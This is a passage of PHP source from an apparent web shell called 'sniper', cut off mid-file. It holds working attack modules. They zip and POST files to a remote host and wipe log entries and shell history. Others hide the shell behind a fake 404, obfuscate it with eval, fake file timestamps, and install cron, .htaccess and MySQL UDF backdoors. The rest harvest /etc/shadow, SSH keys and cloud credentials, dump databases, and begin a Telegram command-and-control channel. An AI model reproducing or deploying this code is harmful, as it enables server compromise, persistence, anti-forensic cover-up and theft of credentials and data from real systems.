            $z->close();
        } else {
            [$c, $o] = $armRun('cd ' . escapeshellarg(dirname($path)) . ' && zip -r -q ' . escapeshellarg($zip) . ' ' . escapeshellarg(basename($path)) . ' 2>&1');
            if (!@file_exists($zip)) $armErr('zip failed (no ZipArchive ext, no zip binary)');
        }
        $zsize = (int)@filesize($zip);
        if ($zsize > 50 * 1024 * 1024) { @unlink($zip); $armErr('zip too large (' . formatBytesHelper($zsize) . ') — max 50MB'); }
        $resp = ''; $code = 0;
        if (function_exists('curl_init')) {
            $ch = curl_init($dest);
            curl_setopt_array($ch, [CURLOPT_POST => true, CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 60,
                CURLOPT_POSTFIELDS => ['file' => new CURLFile($zip), 'name' => basename($path)],
                CURLOPT_SSL_VERIFYPEER => false]);
            $resp = (string)curl_exec($ch);
            $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            $err = (string)curl_error($ch);
            curl_close($ch);
        } else {
            $ctx = @stream_context_create(['http' => ['method' => 'POST', 'timeout' => 60]]);
            $resp = (string)@file_get_contents($dest, false, $ctx);
        }
        @unlink($zip);
        $armDone("EXFIL COMPLETE — " . basename($path) . " (" . formatBytesHelper($zsize) . " zipped)\n"
            . "remote said (HTTP {$code}):\n{$resp}\n" . ($err !== '' ? "curl note: {$err}\n" : ''));
    }

    // ---- 16. LOG CLEANER ----
    case 'logclean': {
        $ip = $armP('ip');
        $user = $armP('user');
        $backup = !empty($P['backup']);
        if ($ip === '' && $user === '') $armErr('provide IP and/or username to wipe');
        if (!$confirm) $armAsk(['action' => 'CLEAN LOGS',
                                'wipe traces of' => trim($ip . ' ' . $user),
                                'backup' => $backup ? 'YES (.sniperbak copies)' : 'NO',
                                'warning' => 'Modifies log files to erase traces. Backup recommended. Run LAST before disconnecting.']);
        $logs = ['/var/log/auth.log', '/var/log/syslog', '/var/log/messages', '/var/log/secure',
                 '/var/log/apache2/access.log', '/var/log/apache2/error.log', '/var/log/nginx/access.log',
                 '/var/log/nginx/error.log', '/var/log/mail.log', '/var/log/ufw.log', '/var/log/kern.log'];
        $home = getenv('HOME') ?: '/root';
        $logs[] = $home . '/.bash_history';
        $logs[] = $home . '/.mysql_history';
        $out = "LOG CLEANER\n" . str_repeat('-', 58) . "\n";
        $pats = [];
        if ($ip !== '') $pats[] = preg_quote($ip, '/');
        if ($user !== '') $pats[] = preg_quote($user, '/');
        $rx = implode('|', $pats);
        foreach ($logs as $lg) {
            if (!@file_exists($lg) && !rootExists($lg)) continue;
            if ($backup) {
                if (rootModeOn()) sudoRun('cp -a ' . escapeshellarg($lg) . ' ' . escapeshellarg($lg . '.sniperbak') . ' 2>/dev/null');
                else @copy($lg, $lg . '.sniperbak');
            }
            $sed = "sed -i -E '/({$rx})/d' " . escapeshellarg($lg);
            [$c, $o] = rootModeOn() ? sudoRun($sed . ' 2>&1') : [0, $armSafe($sed . ' 2>&1')];
            $out .= ($c === 0 ? "  [+] cleaned: {$lg}\n" : "  [x] failed:   {$lg} — " . trim((string)$o) . "\n");
            if (basename($lg) === '.bash_history') {
                if (rootModeOn()) sudoRun('truncate -s 0 ' . escapeshellarg($lg) . ' 2>/dev/null');
                else $armSafe('truncate -s 0 ' . escapeshellarg($lg));
                $out .= "      (history truncated)\n";
            }
        }
        $out .= "\n[+] done. Live logs may re-capture current session — run this LAST.\n";
        $armDone($out);
    }

    // ---- 17. STEALTH MODE ----
    case 'stealth': {
        $marker = __FILE__ . '.stealth';
        $enable = ($armP('enable') === '1');
        if ($enable) {
            $ok = @touch($marker);
            if (!$ok && rootModeOn()) { sudoRun('touch ' . escapeshellarg($marker)); $ok = @file_exists($marker); }
            if (!$ok) $armErr('cannot create stealth marker — no write perm on shell dir (try ROOT MODE)');
            $armDone("STEALTH MODE: ON\n\nUnauthenticated visitors now see a fake Apache 404 page.\n"
                . "Login still works — POST password to this URL like before.\n"
                . "Marker: {$marker}\nDisable anytime: ARMORY > STEALTH > DISABLE.\n");
        } else {
            $ok = @unlink($marker);
            if (!$ok && rootModeOn()) { sudoRun('rm -f ' . escapeshellarg($marker)); $ok = !@file_exists($marker); }
            if (!$ok) $armErr('cannot remove stealth marker');
            $armDone("STEALTH MODE: OFF — login page visible again.\n");
        }
    }

    // ---- 18. SELF OBFUSCATOR ----
    case 'obfuscate': {
        $src = (string)@file_get_contents(__FILE__);
        if ($src === '') $armErr('cannot read own source');
        $src = preg_replace('/^<\?php\s*/i', '', $src, 1);
        $src = preg_replace('/\?>\s*$/s', '', $src, 1);
        $enc = base64_encode(gzdeflate($src, 9));
        $stub = "<?php\n// " . sha1((string)mt_rand()) . "\neval(gzinflate(base64_decode('" . $enc . "')));\n";
        $dest = __DIR__ . '/.' . substr(md5('sniper-obf-' . time() . mt_rand()), 0, 10) . '.php';
        $r = @file_put_contents($dest, $stub);
        if ($r === false) $armErr('write failed: ' . $dest);
        $armDone("OBFUSCATED COPY CREATED\n" . str_repeat('-', 58) . "\n"
            . "file: {$dest}\nsize: " . formatBytesHelper((int)@filesize($dest)) . " (original " . formatBytesHelper(strlen($src)) . ")\n"
            . "encoding: gzip + base64 -> eval (source invisible to casual grep)\n\n"
            . "[+] Deploy that file instead of the plain one. Password + all features identical.\n"
            . "[!] Original sniper.php still exists — remove/move it yourself after deploying.\n");
    }

    // ---- 19. TIMESTAMP FAKER ----
    case 'touchfake': {
        $target = $armP('target');
        $ref = $armP('ref');
        $date = $armP('date');
        if ($target === '') $armErr('target path required');
        if (!@file_exists($target) && !rootExists($target)) $armErr('target not found: ' . $target);
        if ($ref === '' && $date === '') $armErr('provide reference file OR date (YYYYMMDDhhmm.ss)');
        if (!$confirm) {
            $before = rootModeOn() ? sudoRun('stat -c "%y" ' . escapeshellarg($target))[1] : $armSafe('stat -c "%y" ' . escapeshellarg($target));
            $armAsk(['action' => 'FAKE TIMESTAMP', 'target' => $target,
                     'new mtime' => $ref !== '' ? 'copy of ' . $ref : $date,
                     'current mtime' => trim((string)$before),
                     'warning' => 'Changes file modification time — anti-forensic.']);
        }
        if ($ref !== '') {
            if (!@file_exists($ref) && !rootExists($ref)) $armErr('reference not found: ' . $ref);
            $cmd = 'touch -r ' . escapeshellarg($ref) . ' ' . escapeshellarg($target);
        } else {
            if (!preg_match('/^\d{8,12}(\.\d{2})?$/', $date)) $armErr('date format: YYYYMMDDhhmm.ss');
            $cmd = 'touch -t ' . escapeshellarg($date) . ' ' . escapeshellarg($target);
        }
        [$c, $o] = rootModeOn() ? sudoRun($cmd . ' 2>&1') : [0, $armSafe($cmd . ' 2>&1')];
        [$c2, $o2] = rootModeOn() ? sudoRun('stat -c "%n  %y" ' . escapeshellarg($target)) : [0, $armSafe('stat -c "%n  %y" ' . escapeshellarg($target))];
        $armDone("TIMESTAMP FAKED\n" . str_repeat('-', 58) . "\n" . trim((string)$o2) . "\n" . ($c !== 0 ? "stderr: " . trim((string)$o) . "\n" : ''));
    }

    // ---- 20. CRON BACKDOOR ----
    case 'cronbackdoor': {
        $sched = $armP('schedule', '*/5 * * * *');
        $cmd = $armP('command');
        $asRoot = !empty($P['root']);
        if ($cmd === '') {
            $cmd = 'cp ' . escapeshellarg(__FILE__) . ' ' . escapeshellarg(getcwd() . '/' . basename(__FILE__)) . ' 2>/dev/null';
        }
        if (!preg_match('/^[\d*\/\,\-\s]+$/', $sched)) $armErr('invalid cron schedule');
        if (!$confirm) $armAsk(['action' => 'INSTALL CRON BACKDOOR', 'schedule' => $sched,
                                'command' => $cmd, 'run as' => $asRoot ? 'ROOT crontab' : 'current user crontab',
                                'warning' => 'Adds persistence — command re-executes on schedule, survives reboot.']);
        $line = "{$sched} {$cmd} #sys-maint";
        $newCron = '(crontab -l 2>/dev/null; echo ' . escapeshellarg($line) . ') | crontab - 2>&1 && echo INSTALLED_OK';
        if ($asRoot) {
            if (!rootModeOn()) $armErr('ROOT MODE required for root crontab');
            [$c, $o] = sudoRun($newCron);
        } else {
            [$c, $o] = rootModeOn() ? sudoRun($newCron) : [0, $armSafe($newCron)];
        }
        [$c2, $o2] = $armRun('crontab -l 2>/dev/null | tail -5');
        $armDone("CRON BACKDOOR\n" . str_repeat('-', 58) . "\n" . trim((string)$o)
            . "\n\ncrontab tail:\n" . trim((string)$o2)
            . "\n\n[+] survives reboot. remove: crontab -l | grep -v sys-maint | crontab -\n");
    }

    // ---- 21. .HTACCESS BACKDOOR ----
    case 'htaccessbd': {
        $dir = $armP('dir', getcwd());
        if ($dir === '') $dir = getcwd();
        if (!@is_dir($dir) && !rootExists($dir, '-d')) $armErr('invalid directory');
        $ext = strtolower($armP('ext', 'css'));
        if (!preg_match('/^[a-z0-9]{2,6}$/', $ext)) $armErr('extension must be 2-6 alphanumeric chars');
        if (!$confirm) $armAsk(['action' => 'INSTALL .HTACCESS BACKDOOR', 'directory' => $dir,
                                'shell extension' => '.' . $ext,
                                'warning' => 'Writes .htaccess + copies shell disguised as .' . $ext . ' file (existing .htaccess backed up). Apache only.']);
        $ht = rtrim($dir, '/') . '/.htaccess';
        $rules = "<FilesMatch \"\\.{$ext}\$\">\n    SetHandler application/x-httpd-php\n</FilesMatch>\n";
        if (@file_exists($ht)) @copy($ht, $ht . '.sniperbak');
        $r1 = @file_put_contents($ht, $rules);
        if ($r1 === false) {
            $tmp = tempnam(sys_get_temp_dir(), 'hta');
            @file_put_contents($tmp, $rules);
            [$c, $o] = rootModeOn() ? sudoRun('cp ' . escapeshellarg($tmp) . ' ' . escapeshellarg($ht) . ' && chmod 644 ' . escapeshellarg($ht)) : [1, ''];
            @unlink($tmp);
            if (!@file_exists($ht) && !rootExists($ht)) $armErr('cannot write .htaccess (try ROOT MODE)');
        }
        $shellName = 'assets.' . $ext;
        $dest = rtrim($dir, '/') . '/' . $shellName;
        $r2 = @copy(__FILE__, $dest);
        if (!$r2) {
            [$c, $o] = rootModeOn() ? sudoRun('cp ' . escapeshellarg(__FILE__) . ' ' . escapeshellarg($dest) . ' && chmod 644 ' . escapeshellarg($dest)) : [1, ''];
            if (!@file_exists($dest) && !rootExists($dest)) $armErr('cannot copy shell (try ROOT MODE)');
        }
        $urlPath = '';
        $docRoot = (string)($_SERVER['DOCUMENT_ROOT'] ?? '');
        if ($docRoot !== '' && strpos($dir, $docRoot) === 0) $urlPath = substr($dir, strlen($docRoot));
        $armDone(".HTACCESS BACKDOOR INSTALLED\n" . str_repeat('-', 58) . "\n"
            . ".htaccess: {$ht}\nshell copy: {$dest}\n\n"
            . "[+] Access: http://target" . ($urlPath !== '' ? $urlPath : '/<dir>') . "/{$shellName}\n"
            . "    (looks like a stylesheet — executes as PHP)\n"
            . "remove: rm {$ht} {$dest}\n");
    }

    // ---- SYSLOOT: important system files viewer + downloader ----
    case 'sysloot': {
        $action = $armP('action', 'list');
        if ($action === 'view') {
            $f = $armP('path', '');
            if ($f === '' || $f[0] !== '/' || strpos($f, "\0") !== false) $armErr('absolute file path required');
            if (!@is_file($f)) $armErr('not a regular file: ' . $f);
            $content = false;
            if (@is_readable($f)) { $content = @file_get_contents($f); }
            if (($content === false || $content === null) && rootModeOn()) {
                [$vc, $vo] = sudoRun('cat -- ' . escapeshellarg($f) . ' 2>/dev/null');
                if ($vc === 0) $content = $vo;
            }
            if ($content === false || $content === null) $armErr('cannot read file — enable ROOT MODE for root-owned files');
            $size = strlen((string)$content);
            $trunc = false;
            if ($size > 262144) { $content = substr((string)$content, 0, 262144); $trunc = true; }
            $out = "== {$f} ==  [" . formatBytesHelper($size) . ($trunc ? ' — DISPLAY TRUNCATED at 256KB, use DOWNLOAD for full file' : '') . "]\n"
                 . str_repeat('-', 58) . "\n" . $content;
            $armDone($out, ['files' => [['path' => $f, 'size' => $size, 'ok' => true]], 'download' => '?download_file=' . rawurlencode($f)]);
        }
        // ---- list mode: collect important system files ----
        $targets = [
            '/etc/passwd', '/etc/shadow', '/etc/group', '/etc/sudoers',
            '/etc/crontab', '/etc/fstab', '/etc/hosts', '/etc/resolv.conf',
            '/etc/hostname', '/etc/os-release', '/etc/issue', '/etc/environment',
            '/proc/version', '/proc/cpuinfo', '/proc/meminfo',
            '/etc/ssh/sshd_config', '/etc/ssh/ssh_host_rsa_key', '/etc/ssh/ssh_host_ed25519_key',
            '/etc/apache2/apache2.conf', '/etc/nginx/nginx.conf',
            '/etc/mysql/my.cnf', '/var/log/auth.log',
            '/etc/php/' . PHP_MAJOR_VERSION . '.' . PHP_MINOR_VERSION . '/php.ini',
        ];
        foreach (['ls /etc/sudoers.d/* 2>/dev/null', 'ls /etc/netplan/*.yaml 2>/dev/null', 'ls /etc/apache2/sites-enabled/* 2>/dev/null', 'ls /etc/nginx/sites-enabled/* 2>/dev/null'] as $lsc) {
            [$lc, $lo] = $armRun($lsc);
            foreach (array_filter(array_map('trim', explode("\n", (string)$lo))) as $extra) {
                if ($extra !== '' && strpos($extra, 'No such file') === false) $targets[] = $extra;
            }
        }
        $homes = [getenv('HOME') ?: '', '/root'];
        [$hc, $ho] = $armRun('ls -d /home/* 2>/dev/null');
        foreach (array_filter(array_map('trim', explode("\n", (string)$ho))) as $h) $homes[] = $h;
        $perHome = ['.ssh/authorized_keys', '.ssh/id_rsa', '.ssh/id_ed25519', '.ssh/id_ecdsa', '.ssh/known_hosts',
                    '.bash_history', '.mysql_history', '.psql_history', '.gitconfig',
                    '.aws/credentials', '.aws/config', '.docker/config.json'];
        foreach (array_unique(array_filter($homes)) as $h) {
            if (!@is_dir($h)) continue;
            foreach ($perHome as $rel) $targets[] = rtrim($h, '/') . '/' . $rel;
        }
        $rows = [];
        $seen = [];
        foreach ($targets as $p) {
            if (isset($seen[$p])) continue;
            $seen[$p] = 1;
            if (!@file_exists($p)) continue;
            $sz = @filesize($p);
            $read = @is_readable($p);
            $rows[] = ['path' => $p, 'size' => ($sz === false ? 0 : (int)$sz), 'ok' => $read, 'root' => !$read];
        }
        usort($rows, function ($a, $b) { return strcmp($a['path'], $b['path']); });
        $nRead = count(array_filter($rows, function ($r) { return $r['ok']; }));
        $nRoot = count($rows) - $nRead;
        $out = "SYSTEM FILES LOOT\n" . str_repeat('-', 58) . "\n"
             . count($rows) . " important file(s) found — {$nRead} readable now, {$nRoot} need ROOT MODE\n"
             . "Click VIEW to see contents, DOWNLOAD to save any file.\n";
        $armDone($out, ['files' => $rows, 'counts' => ['total' => count($rows), 'readable' => $nRead, 'root' => $nRoot]]);
    }

    // ---- MYSQL UDF BACKDOOR (sys_exec) ----
    case 'mysqludf': {
        $action = $armP('action', 'recon');
        $host = $armP('host', 'localhost');
        $user = $armP('user', 'root');
        $pass = $armP('pass', '');
        $arch = ($armP('arch', '64') === '32') ? '32' : '64';
        if (!function_exists('mysqli_connect')) $armErr('mysqli extension not available');
        $my = @mysqli_connect($host, $user, $pass);
        if (!$my) $armErr('MySQL connect failed: ' . (string)mysqli_connect_error());
        $armQ = function (string $sql) use ($my) {
            $r = @mysqli_query($my, $sql);
            if ($r === false) return null;
            $rows = @mysqli_fetch_all($r, MYSQLI_ASSOC);
            return $rows === null ? [] : $rows;
        };
        $ver = (string)mysqli_get_server_info($my);
        $pd = $armQ("SHOW VARIABLES LIKE 'plugin_dir'");
        $plugDir = $pd ? (string)$pd[0]['Value'] : '';
        $sq = $armQ("SHOW VARIABLES LIKE 'secure_file_priv'");
        $sfp = $sq ? (string)$sq[0]['Value'] : '';
        $cq = $armQ('SELECT current_user() AS cu');
        $cu = $cq ? (string)$cq[0]['cu'] : '';
        $existing = $armQ('SELECT name FROM mysql.func');
        $funcOk = is_array($existing);
        $plugExists = ($plugDir !== '' && @is_dir($plugDir));
        $plugWritable = ($plugExists && @is_writable($plugDir));

        if ($action === 'recon') {
            $out = "MYSQL UDF RECON\n" . str_repeat('-', 58) . "\n"
                 . "server version  : {$ver}\n"
                 . "current_user    : {$cu}\n"
                 . "plugin_dir      : {$plugDir}"
                 . ($plugWritable ? '  [WRITABLE by web user — direct install OK]'
                    : ($plugExists ? '  [exists, not writable — need ROOT MODE or FILE priv]' : '  [cannot stat — may differ on DB host]')) . "\n"
                 . "secure_file_priv: " . ($sfp === '' ? '(empty — DUMPFILE anywhere)' : $sfp) . "\n"
                 . "mysql.func      : " . ($funcOk ? 'accessible (DB admin likely)' : 'NOT accessible (need DB root)') . "\n"
                 . "existing UDFs   : " . ($funcOk && count($existing) ? implode(', ', array_column($existing, 'name')) : 'none') . "\n"
                 . "root mode       : " . (rootModeOn() ? 'ON — can write plugin_dir via sudo' : 'off') . "\n\n"
                 . "[*] Install path: " . ($plugWritable ? 'direct write' : (rootModeOn() ? 'root-mode sudo write' : 'FILE-priv DUMPFILE (if secure_file_priv permits)')) . "\n"
                 . "[*] Set action=INSTALL to deploy sys_exec() backdoor.";
            $armDone($out);
        }
        if ($action !== 'install') $armErr('unknown action');

        if (!$confirm) $armAsk(['action' => 'INSTALL MYSQL UDF BACKDOOR',
            'target' => "MySQL {$ver} @ {$host} (user: {$cu})",
            'plugin_dir' => $plugDir,
            'library' => "sniper_udf{$arch}.so (x86_{$arch}, " . ($arch === '64' ? 8040 : 5696) . " bytes)",
            'effect' => 'CREATE FUNCTION sys_exec — persistent OS-command execution from any SQL query',
            'verify' => "SELECT sys_exec('id > /tmp/.sniper_udf_test') will be executed",
        ]);

                $bin = sniper_udf_blob($arch);
        if ($bin === false || strlen($bin) < 512) $armErr('embedded UDF binary corrupted');
        $soName = "sniper_udf{$arch}.so";
        if ($plugDir === '') $armErr('plugin_dir unknown — run RECON first');
        $dest = rtrim($plugDir, '/ ') . '/' . $soName;
        $written = false;
        $method = '';
        if ($plugWritable) {
            $written = (@file_put_contents($dest, $bin) !== false);
            if ($written) $method = 'direct write (plugin_dir writable by web user)';
        }
        if (!$written && rootModeOn()) {
            $t = tempnam(sys_get_temp_dir(), 'sudf');
            @file_put_contents($t, $bin);
            [$rcp] = sudoRun('cp ' . escapeshellarg($t) . ' ' . escapeshellarg($dest) . ' && chmod 755 ' . escapeshellarg($dest));
            @unlink($t);
            if ($rcp === 0) { $written = true; $method = 'root mode: sudo cp into plugin_dir'; }
        }
        if (!$written) {
            $hexSql = "SELECT UNHEX('" . bin2hex($bin) . "') INTO DUMPFILE '" . str_replace("'", "''", $dest) . "'";
            if (@mysqli_query($my, $hexSql)) { $written = true; $method = 'SELECT ... INTO DUMPFILE (FILE privilege)'; }
        }
        if (!$written) {
            $armErr('could not write .so into plugin_dir — plugin_dir not writable, root mode off, DUMPFILE failed '
                  . '(secure_file_priv=' . ($sfp === '' ? 'empty' : $sfp) . '). Run RECON, enable ROOT MODE, retry.');
        }
        @mysqli_query($my, 'DROP FUNCTION IF EXISTS sys_exec');
        if (!@mysqli_query($my, "CREATE FUNCTION sys_exec RETURNS string SONAME '{$soName}'")) {
            $armErr('CREATE FUNCTION failed: ' . (string)mysqli_error($my) . " — .so left at {$dest}");
        }
        $tFile = sys_get_temp_dir() . '/.sniper_udf_test';
        @unlink($tFile);
        $testCmd = 'id > ' . escapeshellarg($tFile) . ' 2>&1';
        @mysqli_query($my, "SELECT sys_exec('" . mysqli_real_escape_string($my, $testCmd) . "')");
        usleep(400000);
        $testOut = @file_exists($tFile) ? @file_get_contents($tFile) : false;
        if (($testOut === false || trim((string)$testOut) === '') && rootModeOn()) {
            [$tc, $to] = sudoRun('cat ' . escapeshellarg($tFile) . ' 2>/dev/null');
            if ($tc === 0) $testOut = $to;
        }
        @unlink($tFile);
        $rceOk = ($testOut !== false && trim((string)$testOut) !== '');
        $out = "MYSQL UDF BACKDOOR INSTALLED\n" . str_repeat('-', 58) . "\n"
             . "method   : {$method}\n"
             . "library  : {$dest}\n"
             . "function : sys_exec(cmd) — runs OS command as mysqld user\n"
             . "verify   : " . ($rceOk ? "RCE CONFIRMED — id output:\n  " . trim((string)$testOut)
                  : "test file not readable (mysql-user perms) — verify manually:\n  SELECT sys_exec('id > /tmp/x'); then read /tmp/x") . "\n\n"
             . "USAGE (any SQL client — webshell-independent RCE):\n"
             . "  SELECT sys_exec('whoami');\n"
             . "  SELECT sys_exec('cp /bin/bash /tmp/b; chmod 4755 /tmp/b');\n\n"
             . "REMOVE:\n  DROP FUNCTION sys_exec;\n  rm {$dest}";
        $armDone($out, ['function' => 'sys_exec', 'library' => $dest, 'rce_confirmed' => $rceOk]);
    }

    // ---- DB FULL DUMP (mysqldump / pg_dump) ----
    case 'dbdump': {
        $armCmd = function (string $cmd): array {
            if (!function_exists('proc_open')) return [-1, '', 'proc_open disabled'];
            $spec = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
            $p = @proc_open($cmd, $spec, $pipes);
            if (!is_resource($p)) return [-1, '', 'proc_open failed'];
            fclose($pipes[0]);
            $o = (string)stream_get_contents($pipes[1]);
            $e = (string)stream_get_contents($pipes[2]);
            fclose($pipes[1]); fclose($pipes[2]);
            return [proc_close($p), $o, $e];
        };
        $type = $armP('dbtype', 'mysql');
        $host = $armP('host', 'localhost');
        $user = $armP('user', 'root');
        $pass = $armP('pass', '');
        $db = $armP('db', '');
        $dir = sys_get_temp_dir() . '/.sniper-dumps';
        if (!@is_dir($dir) && !@mkdir($dir, 0755, true)) $armErr('cannot create dump dir: ' . $dir);
        $stamp = date('Ymd-His');
        if ($type === 'mysql') {
            if (!function_exists('mysqli_connect')) $armErr('mysqli not available');
            $my = @mysqli_connect($host, $user, $pass);
            if (!$my) $armErr('MySQL connect failed: ' . (string)mysqli_connect_error());
            $label = ($db !== '') ? preg_replace('/[^a-zA-Z0-9._-]/', '_', $db) : 'all';
            $file = $dir . '/mysql-' . $label . '-' . $stamp . '.sql';
            [, $binOut] = $armCmd('command -v mysqldump');
            $bin = trim($binOut);
            if ($bin !== '') {
                $args = ' -h ' . escapeshellarg($host) . ' -u ' . escapeshellarg($user)
                      . ' --single-transaction --skip-lock-tables --routines --triggers'
                      . (($db !== '') ? ' --databases ' . escapeshellarg($db) : ' --all-databases');
                $errf = $dir . '/dump.err';
                [$rc, , $e] = $armCmd('MYSQL_PWD=' . escapeshellarg($pass) . ' ' . escapeshellarg($bin) . $args
                    . ' > ' . escapeshellarg($file) . ' 2> ' . escapeshellarg($errf));
                $errTxt = is_file($errf) ? (string)file_get_contents($errf) : '';
                @unlink($errf);
                if ($rc !== 0 || !@is_file($file) || (int)@filesize($file) === 0) {
                    $armErr('mysqldump failed: ' . (strlen($errTxt) ? substr($errTxt, 0, 300) : (strlen($e) ? substr($e, 0, 300) : 'empty output')));
                }
                $method = 'mysqldump binary';
            } else {
                $fh = @fopen($file, 'w');
                if (!$fh) $armErr('cannot write ' . $file);
                fwrite($fh, "-- sniper PHP dump " . date('c') . "\nSET FOREIGN_KEY_CHECKS=0;\n");
                $dbs = [];
                if ($db !== '') {
                    $dbs = [$db];
                } else {
                    $r = @mysqli_query($my, 'SHOW DATABASES');
                    if ($r) {
                        while ($row = mysqli_fetch_row($r)) {
                            if (!in_array($row[0], ['information_schema', 'performance_schema', 'sys', 'mysql'], true)) $dbs[] = $row[0];
                        }
                    }
                }
                $rowsTotal = 0;
                $clean = function ($s) { return str_replace('`', '', (string)$s); };
                foreach ($dbs as $d) {
                    if (!@mysqli_select_db($my, $d)) continue;
                    fwrite($fh, "\nCREATE DATABASE IF NOT EXISTS `{$clean($d)}`;\nUSE `{$clean($d)}`;\n");
                    $tr = @mysqli_query($my, 'SHOW TABLES');
                    if (!$tr) continue;
                    while ($trow = mysqli_fetch_row($tr)) {
                        $t = $clean($trow[0]);
                        $cr = @mysqli_query($my, "SHOW CREATE TABLE `{$t}`");
                        if ($cr) {
                            $c2 = mysqli_fetch_assoc($cr);
                            fwrite($fh, "\nDROP TABLE IF EXISTS `{$t}`;\n" . $c2['Create Table'] . ";\n");
                        }
                        $sel = @mysqli_query($my, "SELECT * FROM `{$t}`");
                        if (!$sel) continue;
                        while ($r2 = mysqli_fetch_assoc($sel)) {
                            $cols = '`' . implode('`, `', array_map($clean, array_keys($r2))) . '`';
                            $vals = implode(',', array_map(function ($v) use ($my) {
                                return ($v === null) ? 'NULL' : "'" . mysqli_real_escape_string($my, (string)$v) . "'";
                            }, array_values($r2)));
                            fwrite($fh, "INSERT INTO `{$t}` ({$cols}) VALUES ({$vals});\n");
                            $rowsTotal++;
                            if ($rowsTotal >= 200000) {
                                fwrite($fh, "\n-- sniper: stopped at 200000 rows (PHP fallback cap)\n");
                                break 2;
                            }
                        }
                    }
                }
                fclose($fh);
                $method = 'pure PHP fallback (mysqldump binary missing on target)';
            }
            @chmod($file, 0600);
            $size = (int)@filesize($file);
            $out = "DATABASE DUMP COMPLETE\n" . str_repeat('-', 58) . "\n"
                 . "type   : MySQL @ {$host}\n"
                 . "db     : " . (($db !== '') ? $db : 'ALL databases') . "\n"
                 . "method : {$method}\n"
                 . "file   : {$file}\n"
                 . "size   : " . formatBytesHelper($size) . "\n"
                 . "hint   : grep INSERT lines — creds usually in users/options/wp_users tables";
            $armDone($out, ['files' => [['path' => $file, 'size' => $size]], 'download' => '?download_file=' . rawurlencode($file)]);
        }
        if ($type === 'postgres') {
            $label = ($db !== '') ? preg_replace('/[^a-zA-Z0-9._-]/', '_', $db) : 'all';
            $file = $dir . '/pg-' . $label . '-' . $stamp . '.sql';
            [, $binOut] = $armCmd('command -v pg_dump');
            $bin = trim($binOut);
            [, $binAllOut] = $armCmd('command -v pg_dumpall');
            $binAll = trim($binAllOut);
            $errf = $dir . '/dump.err';
            if (($db !== '') && $bin !== '') {
                $cmd = 'PGPASSWORD=' . escapeshellarg($pass) . ' ' . escapeshellarg($bin)
                     . ' -h ' . escapeshellarg($host) . ' -U ' . escapeshellarg($user) . ' -d ' . escapeshellarg($db);
                $used = "pg_dump db={$db}";
            } elseif ($binAll !== '') {
                $cmd = 'PGPASSWORD=' . escapeshellarg($pass) . ' ' . escapeshellarg($binAll)
                     . ' -h ' . escapeshellarg($host) . ' -U ' . escapeshellarg($user);
                $used = 'pg_dumpall (all databases + roles)';
            } else {
                $armErr('pg_dump / pg_dumpall not installed on this box — try another method');
            }
            [$rc, , $e] = $armCmd($cmd . ' > ' . escapeshellarg($file) . ' 2> ' . escapeshellarg($errf));
            $errTxt = is_file($errf) ? (string)file_get_contents($errf) : '';
            @unlink($errf);
            if ($rc !== 0 || !@is_file($file) || (int)@filesize($file) === 0) {
                $armErr('pg dump failed: ' . (strlen($errTxt) ? substr($errTxt, 0, 300) : (strlen($e) ? substr($e, 0, 300) : 'empty output')));
            }
            @chmod($file, 0600);
            $size = (int)@filesize($file);
            $out = "DATABASE DUMP COMPLETE\n" . str_repeat('-', 58) . "\n"
                 . "type   : PostgreSQL @ {$host}\n"
                 . "method : {$used}\n"
                 . "file   : {$file}\n"
                 . "size   : " . formatBytesHelper($size);
            $armDone($out, ['files' => [['path' => $file, 'size' => $size]], 'download' => '?download_file=' . rawurlencode($file)]);
        }
        $armErr('dbtype must be mysql or postgres');
    }
    // ---- TELEGRAM C2: token-based exfil + background bot ----
    case 'tgc2': {
        @set_time_limit(300);
        $action = $armP('action', 'status');
        $cfgFile = __FILE__ . '.tg';
        $loadCfg = function () use ($cfgFile) {
            if (!@is_file($cfgFile)) return null;
            $c = json_decode((string)@file_get_contents($cfgFile), true);
            return is_array($c) ? $c : null;
        };
        $saveCfg = function (array $c) use ($cfgFile) {
            @file_put_contents($cfgFile, json_encode($c));
            @chmod($cfgFile, 0600);
        };
        $cfg = $loadCfg();
        $pidAlive = function ($pid) use ($armSafe) {
            if (!$pid) return false;
            $o = $armSafe('ps -p ' . (int)$pid . ' -o pid= 2>/dev/null');
            return trim((string)$o) !== '';
        };
        // send a file (big text -> doc, small -> message)
        $push = function (string $label, string $content, array &$log) use ($cfg) {
            $content = (string)$content;
            if ($content === '') { $log[] = "  [x] {$label}: empty — skipped"; return; }
            if (strlen($content) > 12000) {
                $tf = tempnam(sys_get_temp_dir(), 'tg') . '.txt';
                file_put_contents($tf, $content);
                $r = sniper_tg_senddoc($cfg['token'], $cfg['chat_id'], $tf, $label);
                @unlink($tf);
                $log[] = !empty($r['ok']) ? "  [+] {$label}: sent as document (" . formatBytesHelper(strlen($content)) . ")"
                    : "  [x] {$label}: FAIL — " . ($r['description'] ?? 'telegram error');
            } else {
                $r = sniper_tg_send($cfg['token'], $cfg['chat_id'], "== {$label} ==\n" . $content);
                $log[] = !empty($r['ok']) ? "  [+] {$label}: sent (" . formatBytesHelper(strlen($content)) . ")"
                    : "  [x] {$label}: FAIL — " . ($r['description'] ?? 'telegram error');
            }
        };
        $pushDoc = function (string $path, string $caption, array &$log) use ($cfg) {
            if (!@is_file($path)) { $log[] = "  [x] missing: {$path}"; return; }
            $sz = @filesize($path);
            if ($sz > 52428800) { $log[] = "  [x] {$path}: >50MB — telegram limit"; return; }
            $r = sniper_tg_senddoc($cfg['token'], $cfg['chat_id'], $path, $caption);
            $log[] = !empty($r['ok']) ? "  [+] {$caption}: sent (" . formatBytesHelper((int)$sz) . ")"
                : "  [x] {$caption}: FAIL — " . ($r['description'] ?? 'telegram error');
        };

        if ($action === 'setup') {
            $token = $armP('token', '');
            $chatIn = $armP('chat_id', '');
            if ($token === '') $armErr('bot token required — get it from @BotFather on Telegram');
            if (!preg_match('/^\d{6,}:[A-Za-z0-9_-]{20,}$/', $token)) $armErr('token format looks wrong (expected 123456789:AAxxxx...)');
            $me = sniper_tg_api($token, 'getMe', []);
            if (empty($me['ok'])) $armErr('token INVALID — telegram: ' . substr((string)($me['description'] ?? json_encode($me)), 0, 150));
            $botName = (string)($me['result']['username'] ?? 'bot');
            $chatId = $chatIn;
            if ($chatId === '') {
                $upd = sniper_tg_api($token, 'getUpdates', ['limit' => 25]);
                foreach ((array)($upd['result'] ?? []) as $u) {
